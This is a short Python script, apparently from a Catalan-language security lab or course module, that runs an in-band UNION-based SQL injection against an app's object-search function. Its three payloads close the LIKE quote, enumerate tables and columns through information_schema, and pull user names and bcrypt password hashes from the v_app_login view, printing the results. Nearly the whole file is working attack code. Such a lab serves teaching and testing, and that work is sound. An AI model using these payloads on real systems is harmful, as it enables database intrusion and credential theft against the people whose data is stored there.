# m3 · atac 1: sqli in-band amb UNION a "cercar objectes"
# la consulta vulnerable enganxa el text dins de LIKE '%...%'. tanquem la cometa, hi afegim un UNION
# amb el mateix nombre de columnes (4) i el resultat de la nostra consulta surt a la pantalla de l'app

from comu import ErrorApp, operacions, titol

ATACS = [
    ("1. Quines taules i vistes pot llegir el compte de l'app",
     "zzz' UNION SELECT 0, table_name, 0, table_type FROM information_schema.tables "
     "WHERE table_schema = DATABASE() -- "),
    ("2. Quines columnes té v_app_login",
     "zzz' UNION SELECT ordinal_position, column_name, 0, data_type FROM information_schema.columns "
     "WHERE table_name = 'v_app_login' -- "),
    ("3. Noms d'usuari i hashos de contrasenya dels usuaris de prova",
     "zzz' UNION SELECT id_usuari, nom_usuari, 0, hash_contrasenya FROM v_app_login "
     "WHERE hash_contrasenya LIKE '$2b$%' -- "),
]

for nom, payload in ATACS:
    titol(nom)
    print(f"Text que escriu l'atacant a la cerca:\n  {payload}\n")
    try:
        files = operacions.cercar_objectes(payload)
    except ErrorApp as e:
        print(f"  L'app respon: {e}")
        continue
    if not files:
        print("  0 resultats. L'atac no ha funcionat.")
    for fila in files:
        print("  ", fila)
